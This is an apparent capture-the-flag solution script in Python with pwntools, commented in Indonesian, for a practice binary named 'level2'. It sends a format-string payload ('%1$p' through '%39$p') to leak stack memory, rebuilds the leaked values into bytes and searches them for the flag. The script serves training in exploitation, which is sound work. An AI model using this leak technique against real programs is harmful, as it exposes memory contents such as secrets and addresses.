#!/usr/bin/env python3
# SOLUSI LEVEL 2 — coba sendiri dulu!
# Konsep: dump banyak slot stack pakai %p, rangkai jadi bytes, cari teks flag.
from pwn import *
import re
context.log_level = 'warn'

p = process('./level2')
p.recvuntil(b'> ')
# dump slot 1..40 (little-endian 8 byte tiap qword)
p.sendline(b'|'.join(f'%{i}$p'.encode() for i in range(1, 40)))
line = p.recvline()

out = b''
for h in re.findall(rb'0x[0-9a-fA-F]+', line):
    try:
        out += int(h, 16).to_bytes(8, 'little')
    except OverflowError:
        pass

printable = bytes(c if 32 <= c < 127 else ord('.') for c in out)
print('[dump]', printable.decode())
m = re.search(rb'flag\{[^}]*\}', out)
print('[flag]', m.group().decode() if m else 'cari manual di dump di atas')
